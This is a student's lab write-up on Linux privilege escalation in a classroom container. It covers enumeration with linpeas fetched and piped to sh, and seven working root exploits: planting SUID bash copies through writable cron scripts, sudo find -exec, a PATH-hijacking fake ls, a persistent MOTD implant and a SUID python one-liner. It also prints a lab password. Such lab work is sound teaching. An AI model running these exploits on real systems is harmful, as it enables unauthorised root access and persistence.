# SEC-335 Linux Privilege Escalation Lab
 

## Phase 0: Foothold and Enumeration
 
A threat actor starts with an unprivileged shell (for example after phishing or credential theft). The first step is **enumeration**: mapping what is misconfigured, unusual, or writable.
 
### Connect and confirm identity
 
```bash
ssh -p 10001 bthomas@192.168.3.205
id; sudo -l
```
 
- `ssh -p 10001 bthomas@192.168.3.205` opens a remote shell; `-p` selects the per-container port (ws-01 = 10001, ws-02 = 10002, and so on). Password: `ChamplainPickles1`.
- `id` shows uid, gid and groups. Expect `uid=1001(bthomas)` and `groups=...,1002(lab)`. Not root, not in `sudo`.
- `;` runs the next command afterward. `sudo -l` lists what you may run as root without executing anything. (V2 shows up here.)

<img width="860" height="173" alt="image" src="https://github.com/user-attachments/assets/2d879b61-727b-433b-a48b-390ebf08a83a" />
 
### Automated discovery: linpeas.sh
 
```bash
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# offline alternative: scp linpeas.sh to the container, then:
bash linpeas.sh
```
 
- `curl` downloads a URL; `-s` silences progress output; `-L` follows redirects.
- `|` pipes the downloaded script straight into `sh`, which executes it.
- linpeas color-codes findings by likelihood of leading to root. Red/yellow items map to this lab's vectors.

<img width="741" height="419" alt="image" src="https://github.com/user-attachments/assets/99f2a9ca-b713-4486-9f2a-0c14dfffa9aa" />

[Linpeas Running Video](https://drive.google.com/file/d/1cfgOBeHcnkwPfXfnmLGuMFdd2H9494N_/view?usp=sharing)

> This video was recorded of the execution, and was my reference instead of scrolling through the terminal window to see what was what

| linpeas section | Lab vector it reveals |
|---|---|
| SUID binaries | V7 (`/opt/lab/bin/python3` stands out from stock `/usr/bin/*`) |
| sudo (`sudo -l` output) | V2 (`NOPASSWD: /usr/bin/find /opt/lab/tools/*`) |
| Cron jobs and writable cron files | V1, V3, V4 (`/etc/cron.d/lab-*`, world-writable scripts, missing `agent` binary) |
| Writable PATH dirs / PATH abuse | V5 (`/etc/profile.d/lab-path.sh` adds `/opt/lab/bin`) |
| World-writable directories | V1, V4, V5, V6 |
 
### Manual enumeration
 
```bash
id; sudo -l                                         # who am I, what can I run as root?
find / -perm -4000 -type f 2>/dev/null              # SUID binaries -> V7
ls -la /etc/cron.d/ /etc/crontab                    # root-scheduled jobs -> V1, V3, V4
grep -R "" /etc/cron.d/ 2>/dev/null                 # which scripts root runs
find /opt /usr/local /etc -writable -type d 2>/dev/null   # writable dirs -> V1, V4, V5, V6
find /opt /etc -writable -type f 2>/dev/null        # writable root-owned files -> V3
cat /etc/profile.d/*.sh                             # PATH manipulation -> V5
```
 
| Command | What it does |
|---|---|
| `find / -perm -4000 -type f` | Searches the whole filesystem for regular files with the SUID bit (`-perm -4000`). Expect stock `sudo`, `su`, `mount`, plus the anomaly `/opt/lab/bin/python3`. |
| `2>/dev/null` | Redirects the error stream (2) to the discard device so "Permission denied" noise is hidden. |
| `ls -la /etc/cron.d/ /etc/crontab` | Long listing (`-l`) including hidden files (`-a`) of the scheduler's job files. Look for `lab-*`. |
| `grep -R "" /etc/cron.d/` | `-R` recurses; the empty pattern matches every line, so it prints every job line. |
| `find ... -writable -type d` | Directories (`-type d`) that your account may write to. |
| `find ... -writable -type f` | Regular files you may rewrite. A root-run file you can rewrite is V3. |
| `cat /etc/profile.d/*.sh` | Prints login-time scripts; the `*.sh` glob expands to every `.sh` file. V5 hides here. |
 
<img width="467" height="450" alt="image" src="https://github.com/user-attachments/assets/6f53e85c-1116-4c06-ba20-5912c94a76c6" />

<img width="491" height="245" alt="image" src="https://github.com/user-attachments/assets/9968c8df-1b77-4062-a992-9df3f0fe8a97" />

<img width="900" height="444" alt="image" src="https://github.com/user-attachments/assets/0b1052ad-10c2-4dde-91b5-4c46c477c8a4" />

<img width="486" height="68" alt="image" src="https://github.com/user-attachments/assets/8e4e713a-c189-4728-9ace-59d36fbc8ff9" />

<img width="399" height="132" alt="image" src="https://github.com/user-attachments/assets/0b3bb979-b8b4-4239-a781-63c5b6565ece" />

<img width="508" height="500" alt="image" src="https://github.com/user-attachments/assets/3f91da50-96b5-4467-bfc4-15c2a4aaba99" />

<img width="535" height="423" alt="image" src="https://github.com/user-attachments/assets/177e8474-10cf-44cf-b41a-738fca538b6c" />

<img width="521" height="486" alt="image" src="https://github.com/user-attachments/assets/61a07c90-23c2-4a25-a232-5eca77d4b716" />

<img width="580" height="471" alt="image" src="https://github.com/user-attachments/assets/ad131add-78b3-4ddb-99fb-1e62c5424088" />

<img width="568" height="487" alt="image" src="https://github.com/user-attachments/assets/182d0529-bb12-490e-8337-90ea30754d36" />

<img width="600" height="484" alt="image" src="https://github.com/user-attachments/assets/43e16ba9-fdfd-4a37-929e-a3a8603b9cd3" />

<img width="685" height="497" alt="image" src="https://github.com/user-attachments/assets/522e3190-5db8-4ebb-8334-b7d785248412" />

<img width="536" height="491" alt="image" src="https://github.com/user-attachments/assets/9f360536-10ac-4fa1-8d9a-41d0bdaf5d87" />





 
### The seven vectors identified
 
| # | Vector | Where it was found | Evidence |
|---|---|---|---|
| V1 | Writable directory + root cron | `/etc/cron.d/lab-backup`, `/opt/lab/bin` | `/opt/lab/bin` is `drwxrwxrwx`; root runs `backup.sh` every 5 min |
| V2 | sudo NOPASSWD wildcard (find) | `sudo -l`, `/etc/sudoers.d/lab-find` | `(ALL) NOPASSWD: /usr/bin/find /opt/lab/tools/*` |
| V3 | World-writable root cron script | `/etc/cron.d/lab-rotate` | `/opt/lab/scripts/rotate.sh` is `-rwxrwxrwx` |
| V4 | Missing binary on writable path | `/etc/cron.d/lab-agent` | `/opt/lab/bin/agent` does not exist; directory is 0777 |
| V5 | Root PATH hijack | `/etc/profile.d/lab-path.sh` | `export PATH="/opt/lab/bin:$PATH"` |
| V6 | World-writable MOTD directory | `/etc/update-motd.d/` | Directory is `drwxrwxrwx`; scripts run as root at login |
| V7 | SUID Python | `find / -perm -4000` | `/opt/lab/bin/python3` is `-rwsr-xr-x root root` |
 
 
---
 
## V1: Writable Directory + Root Cron
 
**Misconfiguration:** `/opt/lab/bin` is mode 0777, and root runs `/opt/lab/bin/backup.sh` every 5 minutes via `/etc/cron.d/lab-backup`.
 
**Weakness exploited:** The cron schedule and owner are safe, but the contents of the script are not. Because the script and its directory are world-writable, an ordinary user can change what root executes on the next run.
 
### Discovery
 
```bash
cat /etc/cron.d/lab-backup
ls -la /opt/lab/bin/
```
 
- The cron line `*/5 * * * * root /opt/lab/bin/backup.sh` means: every 5 minutes, as root, run that script.
- `drwxrwxrwx` on `/opt/lab/bin` and `-rwxrwxrwx` on `backup.sh` mean anyone may modify the script.

<img width="453" height="152" alt="image" src="https://github.com/user-attachments/assets/3dffce46-b0fa-4a54-ac52-468ea49320e5" />

 
### Exploitation
 
```bash
cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```
 
- `cat > file <<'EOF'` is a heredoc: it overwrites the file with the lines that follow until `EOF`. Quoting `'EOF'` stops `$` expansion.
- `#!/bin/bash` is the shebang that selects the interpreter.
- `cp /bin/bash /tmp/rootshell` copies the system shell. `&&` runs the next command only if the copy succeeded.
- `chmod u+s /tmp/rootshell` sets the SUID bit. Since cron runs this as root, the copy is root-owned and SUID.
Wait up to 5 minutes for the `*/5` schedule. Time you actually waited: [FILL IN]
 
```bash
/tmp/rootshell -p
id
```
 
- `-p` makes bash keep its privileged effective UID instead of dropping to your real user.
- `id` should print `uid=0(root)`.

`ss -plunt` with the last line showing you are root and your hostname visible. Run it from the root shell:
 
```bash
ss -plunt
```

### Proof 

<img width="899" height="259" alt="image" src="https://github.com/user-attachments/assets/5cdad54f-4b06-4083-8e7f-c030c94ec8fc" />
 
### Remediation
 
Scripts run by root should be owned by root and mode `0755`. Script directories must be root-writable only (`0755`, `root:root`). World-writable directories must never sit next to anything root executes.
 
---
 
## V2: sudo NOPASSWD Wildcard (find)
 
**Misconfiguration:** `/etc/sudoers.d/lab-find` contains:
 
```
%lab ALL=(ALL) NOPASSWD: /usr/bin/find /opt/lab/tools/*
```
 
Reading it: `%lab` = group `lab`; `ALL` = any host; `(ALL)` = as any user; `NOPASSWD` = no password; the rest is the supposedly allowed command.
 
**Weakness exploited:** The `*` wildcard matches any arguments, and `find` has `-exec`, which runs arbitrary programs. A "narrow" rule therefore grants a full root shell (documented on GTFOBins).
 
### Discovery
 
```bash
sudo -l
```
 
`sudo -l` lists your sudo rights without running anything.
 
<img width="838" height="125" alt="image" src="https://github.com/user-attachments/assets/852c931a-7a03-47bd-870b-437ee423b258" />
 
### Exploitation
 
```bash
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
id
```
 
- `sudo find ...` runs `find` as root, which the rule allows.
- `-exec /bin/bash -p \;` runs bash for each result; `-p` preserves the root effective UID.
- `\;` ends the `-exec` command; the backslash stops your own shell from consuming the semicolon.
- No waiting is needed; sudo grants root immediately.
### Proof (single screenshot)
 
Show the `find` command, the `id` command, root output, and your hostname.
 
<img width="440" height="83" alt="image" src="https://github.com/user-attachments/assets/a772739f-d81d-4460-ae4a-4617dd490c1b" />
 
### Remediation
 
No wildcards in sudoers command lists. Allow exact binaries with fixed arguments, or a reviewed wrapper script. Make `sudo -l` the first step of any enumeration.
 
---
 
## V3: World-Writable Root Cron Script
 
**Misconfiguration:** `/opt/lab/scripts/rotate.sh` is mode 0777 and run by root every 5 minutes via `/etc/cron.d/lab-rotate`.
 
**Weakness exploited:** The contents of a root-executed file matter, not just its path. Mode 0777 lets anyone rewrite what root will run. (Lab note from the guide: mode 666 would remove the execute bit and break the benign script, so 777 was required.)
 
### Discovery
 
```bash
ls -la /opt/lab/scripts/rotate.sh
cat /etc/cron.d/lab-rotate
find / -perm -0002 -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev|run|tmp|var/tmp)'
```
 
- `-perm -0002` matches files with the "other write" bit set (world-writable).
- `grep -v -E '^/(proc|sys|dev|run|tmp|var/tmp)'` hides expected noisy paths (`-v` inverts the match, `-E` enables extended regex, `^` anchors to line start).
![V3 - discovery](PASTE-SCREENSHOT-HERE)
 
### Exploitation
 
```bash
cat > /opt/lab/scripts/rotate.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```
 
Only the contents change, so the file stays executable and no `chmod +x` is needed. Wait up to 5 minutes. Time you actually waited: [FILL IN]
 
```bash
/tmp/rootshell -p
id
```
 
### Proof (single screenshot)
 
One image showing the output of the script you created, `/tmp/rootshell -p`, `id`, and your hostname.
 
<img width="667" height="315" alt="image" src="https://github.com/user-attachments/assets/9824cd91-4c90-4973-8184-13ec9337a2dc" />
 
### Remediation
 
Root-run scripts must be owned by root and mode `0755`. Audit cron-referenced files for their modes regularly; a world-writable file referenced from `/etc/cron.d/` is an incident, not a finding.
 
---
 
## V4: Missing Binary on a Writable Path
 
**Misconfiguration:** `/etc/cron.d/lab-agent` runs `/opt/lab/bin/agent`, which does not exist, inside the world-writable `/opt/lab/bin`.
 
**Weakness exploited:** Cron runs whatever is at that path, as root, regardless of who created it. A dangling reference in a location attackers control is an invitation to plant the binary.
 
### Discovery
 
```bash
cat /etc/cron.d/lab-agent
ls -la /opt/lab/bin/agent
ls -ld /opt/lab/bin
```
 
- `ls -la /opt/lab/bin/agent` returning `No such file or directory` is the finding.
- `ls -ld` shows the directory's own attributes (`-d`) rather than its contents; `drwxrwxrwx` means you can create files there.

<img width="482" height="132" alt="image" src="https://github.com/user-attachments/assets/d0310937-8428-4751-9906-26a8088ed1fa" />
 
### Exploitation
 
```bash
cat > /opt/lab/bin/agent <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```
 
`chmod +x` is required because a new file has no execute bit and cron will not run a non-executable file. Wait up to 5 minutes. Time you actually waited: [FILL IN]
 
```bash
/tmp/rootshell -p
id
```
 
### Proof (single screenshot)
 
One image showing the output of the agent script you created, `/tmp/rootshell -p`, `id`, and your hostname.
 
<img width="527" height="128" alt="image" src="https://github.com/user-attachments/assets/d1038078-780b-4f78-b7ee-250d3839e1be" />
 
### Remediation
 
Every binary referenced by cron must live in a root-only-writable directory. Monitor for schedule entries that reference missing files.
 
---
 
## V5: Root PATH Hijack (profile.d)
 
**Misconfiguration:** `/etc/profile.d/lab-path.sh` prepends the world-writable `/opt/lab/bin` to the login-shell PATH:
 
```bash
export PATH="/opt/lab/bin:$PATH"
```
 
**Weakness exploited:** The shell runs the first match for a bare command name. With a writable directory first in root's PATH, a planted `ls` runs with root privileges whenever root runs `ls` in a login shell. You are attacking lookup order, not a program.
 
### Discovery
 
```bash
cat /etc/profile.d/lab-path.sh
echo $PATH
ls -ld /opt/lab/bin
```
 
<img width="811" height="114" alt="image" src="https://github.com/user-attachments/assets/270535a3-8812-4140-a575-4a1da627b4f5" />
 
### Exploitation
 
```bash
cat > /opt/lab/bin/ls <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
exec /usr/bin/ls "$@"
EOF
chmod +x /opt/lab/bin/ls
```
 
- `exec /usr/bin/ls "$@"` replaces the script with the real `ls` and passes along every argument, so the user notices nothing.
- `chmod +x` is needed, otherwise the shell skips the file and finds the real `ls` further down PATH.
**Trigger:** the payload fires the next time root starts a login shell (for example `su -`, `bash -l`, or a new SSH session as root) and runs a bare `ls`.
 
> MISSING: `bthomas` is not root and not in `sudo`, so I can't tell how the root login shell gets triggered in your environment. Document how it happened for you (for example, from a root shell you already obtained via another vector, or something your instructor ran).
 
**Trigger:** the payload fires the next time root starts a login shell (for example `su -`, `bash -l`, or a new SSH session as root) and runs a bare `ls`.

**Trigger method used:** `bthomas` can't log in as root directly, so I simulated the root login from a root shell I already had via V2. From that shell I ran `su -` (a root login shell, which applies `/etc/profile.d/lab-path.sh`) and then `ls`, which ran my planted script as root.

```bash
sudo find /opt/lab/tools/ -exec /bin/bash -p \;   # root shell via V2
rm -f /tmp/rootshell                              # clear the old copy so the timestamp proves this trigger
su -                                              # root login shell
ls                                                # planted ls runs as root
exit                                              # repeat until back at bthomas@ws-01
stat /tmp/rootshell                               # fresh timestamp, root-owned, SUID (mode 4755)
/tmp/rootshell -p
id
```

`stat` is used instead of `ls -la` because the planted `ls` would run as `bthomas` and print a `cp` permission error.
 
### Proof (single screenshot)
 
One image showing the output of the planted script in `/opt/lab/bin/`, `/tmp/rootshell -p`, `id`, and your hostname.
 
<img width="470" height="439" alt="image" src="https://github.com/user-attachments/assets/27631459-b96b-4629-a8eb-99e57818ac7a" />
 
### Remediation
 
PATH for privileged shells must contain only trusted, root-owned directories. sudo does this via `secure_path`; `/etc/profile.d` must be audited the same way. Never put world-writable directories in any PATH root inherits.
 
---
 
## V6: World-Writable MOTD Directory
 
**Misconfiguration:** `/etc/update-motd.d/` is mode 0777.
 
**Weakness exploited:** `pam_motd` rebuilds the login banner at every SSH login by running the scripts in this directory as root. A writable directory lets you add your own script, which then runs as root on every login until removed (so this is also a persistence lesson).
 
### Discovery
 
```bash
ls -ld /etc/update-motd.d/
ls -la /etc/update-motd.d/
```
 
Number prefixes (`00-`, `10-`, `90-`) set run order; a `99-` name runs last.
 
<img width="677" height="240" alt="image" src="https://github.com/user-attachments/assets/51166e63-be3f-45e6-8d73-dbb562cba61f" />
 
### Exploitation
 
```bash
cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
```
 
`chmod +x` is required because pam_motd only runs executable files. Trigger by logging in again over SSH:
 
```bash
ssh -p 10001 bthomas@192.168.3.205
ls -la /tmp/rootshell
/tmp/rootshell -p
id
```
 
### Proof (Single Screenshot)
 
One image showing the planted script output, the SSH login, `ls -la /tmp/rootshell`, `/tmp/rootshell -p`, `id`, and your hostname.
 
<img width="791" height="774" alt="image" src="https://github.com/user-attachments/assets/3e687e36-94c5-4c95-846e-09dc667ad487" />
 
### Persistence and cleanup
 
The implant survives every login until removed:
 
```bash
rm /etc/update-motd.d/99-lab-pwn
```
 
### Remediation
 
`/etc/update-motd.d` must be `root:root 0755`. Anything else turns every login into a root execution event for all users.
 
---
 
## V7: SUID Python
 
**Misconfiguration:** `/opt/lab/bin/python3` is a full copy of Python 3.10 with the SUID bit set, owned by root.
 
**Weakness exploited:** SUID makes a program run with its owner's privileges. A general-purpose interpreter can open files and run commands, so a SUID Python is effectively a root shell. Legitimate SUID tools like `sudo` are written to drop privileges; interpreters are not (documented on GTFOBins).
 
### Discovery
 
```bash
find / -perm -4000 -type f 2>/dev/null
ls -la /opt/lab/bin/python3
```
 
Stock results are `/usr/bin/sudo`, `/usr/bin/su`, `/usr/bin/mount`. The anomaly is `/opt/lab/bin/python3`; the `s` in `-rwsr-xr-x` is the SUID bit.
 
<img width="419" height="437" alt="image" src="https://github.com/user-attachments/assets/a5048f4b-7594-476d-b8d2-2cec7919c759" />
 
### Exploitation
 
```bash
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
```
 
- `-c` runs the following text as a Python program.
- Single quotes stop your shell from interpreting the Python code.
- `os.setuid(0)` promotes the real UID to 0; this is allowed because the effective UID is already 0 via SUID.
- `os.system("/bin/bash")` starts a shell inside that now-root process.
### Proof (single screenshot)
 
One image showing the one-liner, the `id` output (`uid=0`), and your hostname.
 
<img width="601" height="66" alt="image" src="https://github.com/user-attachments/assets/9ca9eea0-b86e-49ae-8754-c23bf88fb21c" />
 
### Remediation
 
Never set SUID on scripting interpreters; remove it with `chmod u-s /opt/lab/bin/python3`. Treat any SUID binary outside `/usr/bin`, `/usr/sbin`, `/bin`, `/sbin` with suspicion.
 
---
 
## Summary Table
 
| # | Vector | Discovery shortcut | Exploit (one line) | Wait | Root achieved |
|---|---|---|---|---|---|
| V1 | Writable dir + root cron | `cat /etc/cron.d/lab-backup` | overwrite `backup.sh` | up to 5 min | [ ] |
| V2 | sudo NOPASSWD find | `sudo -l` | `sudo find ... -exec /bin/bash -p \;` | none | [ ] |
| V3 | Writable cron script | `find / -perm -0002 -type f` | overwrite `rotate.sh` | up to 5 min | [ ] |
| V4 | Missing cron binary | cron references nonexistent file | plant `/opt/lab/bin/agent` | up to 5 min | [ ] |
| V5 | Root PATH hijack | `cat /etc/profile.d/lab-path.sh` | plant `/opt/lab/bin/ls` | next root login shell | [ ] |
| V6 | Writable MOTD dir | `ls -ld /etc/update-motd.d` | drop `99-lab-pwn` | next SSH login | [ ] |
| V7 | SUID Python | `find / -perm -4000` | `python3 -c 'import os; os.setuid(0); ...'` | none | [ ] |
 
---
 
## Cleanup
 
The host is shared by 25 students, so leave the lab as vulnerable as you found it.
 
```bash
rm -f /tmp/rootshell /tmp/pwned_*
rm -f /etc/update-motd.d/99-lab-pwn
# only if your instructor asks:
rm -f /opt/lab/bin/agent /opt/lab/bin/ls
# restore backup.sh and rotate.sh to their original contents
```
 
---
 
## References
 
1. GTFOBins, "find": https://gtfobins.github.io/gtfobins/find/
2. GTFOBins, "python": https://gtfobins.github.io/gtfobins/python/
3. PEASS-ng (linpeas.sh): https://github.com/peass-ng/PEASS-ng
4. GNU findutils manual: https://www.gnu.org/software/findutils/manual/html_node/find_html/
5. sudoers(5): https://www.sudo.ws/docs/man/sudoers.man/
6. crontab(5): https://man7.org/linux/man-pages/man5/crontab.5.html
7. pam_motd(8): https://man7.org/linux/man-pages/man8/pam_motd.8.html
 
